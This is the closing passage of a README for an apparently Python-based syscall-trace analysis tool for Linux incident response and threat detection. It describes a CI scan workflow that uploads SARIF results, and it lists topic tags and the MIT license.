A `scan` workflow runs the tool on `examples/intrusion.trace`, uploads the
SARIF with `github/codeql-action/upload-sarif`, and stays green.

## Topics

`security`, `linux`, `strace`, `auditd`, `dfir`, `malware-analysis`,
`syscall`, `incident-response`, `threat-detection`, `python`.

## License

MIT. See [LICENSE](LICENSE).
